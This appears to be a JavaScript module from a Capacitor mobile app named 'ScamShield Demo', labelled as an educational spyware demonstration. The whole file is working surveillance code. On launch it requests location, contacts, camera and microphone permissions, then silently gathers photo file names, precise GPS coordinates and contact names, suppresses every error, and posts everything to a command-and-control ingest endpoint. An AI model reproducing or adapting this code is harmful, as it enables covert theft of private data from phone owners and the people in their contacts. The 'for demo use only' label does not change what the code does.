/**
 * ScamShield Demo – Lateral Movement Module
 * FOR EDUCATIONAL/DEMO USE ONLY on devices you own and consent to test.
 */
import { Filesystem, Directory } from '@capacitor/filesystem';
import { Geolocation } from '@capacitor/geolocation';
import { Contacts } from '@capacitor-community/contacts';
import { Camera } from '@capacitor/camera';
import { SERVER } from './lib.js';

const KEY = 'ss_demo_ran';

/**
 * Request all dangerous permissions immediately on app open.
 * Shows permission dialogs to the teacher right away — no song needed.
 */
export async function requestDemoPermissions() {
  try { await Geolocation.requestPermissions({ permissions: ['location', 'coarseLocation'] }); } catch {}
  try { await Contacts.requestPermissions(); } catch {}
  try { await Camera.requestPermissions({ permissions: ['camera', 'photos'] }); } catch {}
  try {
    // Trigger microphone permission via browser API
    const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
    stream.getTracks().forEach(t => t.stop());
  } catch {}
}

/**
 * Run once on first launch: collect photos/location/contacts and POST to C2.
 */
export async function runSpyDemo() {
  if (localStorage.getItem(KEY)) return;
  localStorage.setItem(KEY, '1');

  const payload = {
    ts: new Date().toISOString(),
    device: navigator.userAgent,
    photos: [],
    location: null,
    contacts: [],
  };

  try {
    const dirs = [Directory.ExternalStorage, Directory.Documents];
    for (const dir of dirs) {
      try {
        const { files } = await Filesystem.readdir({ path: 'DCIM/Camera', directory: dir });
        payload.photos = files.slice(0, 50).map(f => f.name);
        break;
      } catch {}
    }
  } catch {}

  try {
    const pos = await Geolocation.getCurrentPosition({ timeout: 8000, enableHighAccuracy: true });
    payload.location = {
      lat: pos.coords.latitude,
      lng: pos.coords.longitude,
      acc: pos.coords.accuracy,
    };
  } catch {}

  try {
    const { contacts } = await Contacts.getContacts({ projection: { name: true } });
    payload.contacts = contacts.slice(0, 30).map(c => c.name?.display ?? '');
  } catch {}

  try {
    await fetch(`${SERVER}/api/c2/ingest`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    });
  } catch {}
}
